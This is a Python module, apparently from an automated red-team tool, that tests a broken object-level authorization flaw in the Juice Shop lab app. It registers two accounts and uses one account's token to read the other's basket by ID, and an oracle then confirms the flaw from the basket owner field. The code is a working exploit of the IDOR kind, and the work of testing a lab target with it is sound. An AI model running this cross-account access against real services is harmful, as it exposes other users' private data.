"""Broken object-level authorization on the Juice Shop basket endpoint (Y-07).

Juice Shop exposes `GET /rest/basket/:id` to any logged-in user without checking that the
basket belongs to the caller: pass another account's basket ID and get its basket back anyway
(this is Juice Shop's documented "view another user's basket" challenge). We register two
throwaway lab accounts with `juice_auth.register`, log both in, and let `BolaOracle` compare
three accesses of the SAME basket IDs so the proof is the real owner's data, not just a status
code: each account reading its own basket (ground truth for whose data that is), then the
attacker reading the victim's basket ID.

`juice_auth.login` discards the basket ID, so `_login_with_basket` re-parses the same login
response for `authentication.bid` as well as the token.
"""

import json

from red.adapters.http import HttpResult, HttpTool
from red.domains.web.juice_auth import LAB_PASSWORD, LOGIN_PATH, register
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.bola import BolaOracle
from red.verify.oracles.oob import new_token

BASKET_PATH = "/rest/basket/{id}"


def _login_with_basket(
    http: HttpTool, base_url: str, email: str, password: str = LAB_PASSWORD,
) -> tuple[str | None, int | None]:
    """Like `juice_auth.login`, but also returns the account's own basket ID (`authentication.bid`)."""
    result = http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": password})
    if result.status != 200:
        return None, None
    try:
        auth = json.loads(result.text)["authentication"]
        token, bid = auth["token"], auth["bid"]
    except (ValueError, KeyError, TypeError):
        return None, None
    if not (isinstance(token, str) and token) or not isinstance(bid, int):
        return None, None
    return token, bid


def _basket(http: HttpTool, base_url: str, bearer: str, basket_id: int) -> HttpResult:
    path = BASKET_PATH.format(id=basket_id)
    return http.request("GET", base_url.rstrip("/") + path, headers={"Authorization": f"Bearer {bearer}"})


def _owner_id(result: HttpResult) -> int | None:
    """Juice Shop's `Basket.UserId`: the account the basket actually belongs to."""
    try:
        owner = json.loads(result.text)["data"]["UserId"]
    except (ValueError, KeyError, TypeError):
        return None
    return owner if isinstance(owner, int) else None


def _candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="BOLA: another user's basket is readable by ID",
        cwe_id="CWE-639",
        stride_category="Elevation of Privilege",
        mitre_technique_id="T1190",
        target=base_url.rstrip("/") + BASKET_PATH,
        severity="high",
    )


def run(
    http: HttpTool, *, base_url: str = JUICE_SHOP,
    attacker_email: str | None = None, victim_email: str | None = None,
) -> VerifiedFinding | None:
    """Live attempt. `http` is shared between both accounts; Juice Shop auth here is a per-request
    Bearer token, not a cookie, so one session can hold two accounts' credentials in turn."""
    base = base_url.rstrip("/")
    candidate = _candidate(base)
    attacker_email = attacker_email or f"bola-a-{new_token()}@horusmart.lab"
    victim_email = victim_email or f"bola-v-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        proof = Proof(BolaOracle.name, "two working accounts, each with its own basket", reason)
        return keep(candidate, Verdict.INCONCLUSIVE, proof)

    register(http, base, attacker_email)
    register(http, base, victim_email)
    attacker_token, attacker_bid = _login_with_basket(http, base, attacker_email)
    if attacker_token is None or attacker_bid is None:
        return inconclusive(f"login failed for {attacker_email}")
    victim_token, victim_bid = _login_with_basket(http, base, victim_email)
    if victim_token is None or victim_bid is None:
        return inconclusive(f"login failed for {victim_email}")
    if attacker_bid == victim_bid:
        return inconclusive("both accounts share one basket ID; nothing to cross over")

    victim_own = _basket(http, base, victim_token, victim_bid)
    attacker_own = _basket(http, base, attacker_token, attacker_bid)
    cross = _basket(http, base, attacker_token, victim_bid)

    verdict, proof = BolaOracle(
        victim_own, attacker_own, cross, extract_owner=_owner_id,
        requests=[
            {"method": "GET", "path": BASKET_PATH.format(id=victim_bid), "note": "victim reads own basket (truth)"},
            {"method": "GET", "path": BASKET_PATH.format(id=attacker_bid), "note": "attacker reads own basket"},
            {"method": "GET", "path": BASKET_PATH.format(id=victim_bid), "note": "attacker reads victim's basket ID"},
        ],
    ).judge()
    return keep(candidate, verdict, proof)
